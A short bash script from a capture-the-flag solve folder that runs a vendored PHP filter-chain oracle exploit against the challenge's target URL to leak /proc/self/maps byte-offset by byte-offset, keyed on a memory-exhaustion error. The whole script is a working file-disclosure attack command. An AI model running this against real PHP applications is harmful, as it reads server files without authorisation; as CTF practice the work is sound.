#!/usr/bin/env bash
set -euo pipefail

if [ "$#" -ne 1 ]; then
  echo "usage: $0 <offset>" >&2
  exit 2
fi

CHAL="/Users/jeromequeck/CTF/competitions/r3ctf-2026/challenges/Pwn/definitely-not-a-web-chal"
ATTEMPT="$CHAL/solve/attempt-codex-02"
PREV="$CHAL/solve/attempt-codex-01"
TARGET="$(cat "$ATTEMPT/target_url.txt")"
OFFSET="$1"

cd "$CHAL"
export PYTHONPATH="$PREV/vendor:$PREV/vendor/php_filter_chains_oracle_exploit"

/Users/jeromequeck/CTF/.venv/bin/python \
  "$PREV/vendor/php_filter_chains_oracle_exploit/filters_chain_oracle_exploit.py" \
  --target "$TARGET" \
  --file "/proc/self/maps" \
  --parameter file \
  --data '{"submit":"{}","key":"x"}' \
  --match "Allowed memory size of" \
  --offset "$OFFSET" \
  --log "$ATTEMPT/leak_proc_self_maps_offset_${OFFSET}.log"
